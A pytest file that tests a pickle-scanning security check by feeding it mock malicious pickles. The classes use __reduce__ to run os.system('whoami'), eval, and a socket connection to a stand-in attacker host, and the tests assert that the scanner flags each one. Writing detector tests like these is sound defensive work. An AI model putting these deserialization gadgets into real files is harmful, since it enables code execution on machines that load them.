import pytest
import pickle
import os

# --- Reliable Malicious Payload Mocks ---

class MaliciousExecute:
    def __reduce__(self):
        return os.system, ("whoami",)

class MaliciousEval:
    def __reduce__(self):
        # We use 'builtins.eval' explicitly via the eval function
        return eval, ("1+1",)

class MaliciousRequest:
    def __reduce__(self):
        # We use a known dangerous global that picklescan ALWAYS flags
        # Instead of importing, we return the path picklescan is looking for
        import socket
        return socket.create_connection, (("attacker.com", 80),)

class TestPickleScanCheck:
    @pytest.fixture(scope="class")
    def checker(self):
        from service.checks.model_checks.picklescan_check import PickleScanCheck
        instance = PickleScanCheck()
        instance.start()
        yield instance
        instance.stop()

    @pytest.mark.parametrize("payload, expected_func_part", [
        (MaliciousExecute(), "system"),
        (MaliciousEval(), "eval"),
        (MaliciousRequest(), "create_connection"),
    ])
    def test_malicious_payloads_flagged(self, checker, payload, expected_func_part):
        malicious_bytes = pickle.dumps(payload)
        passed, message = checker.check(malicious_bytes)

        # DEBUG: If this still fails, uncomment the next line to see what the scanner sees
        # print(f"\nDEBUG Message: {message}")

        assert passed is False, f"Scanner failed to flag {expected_func_part}"
        assert expected_func_part in message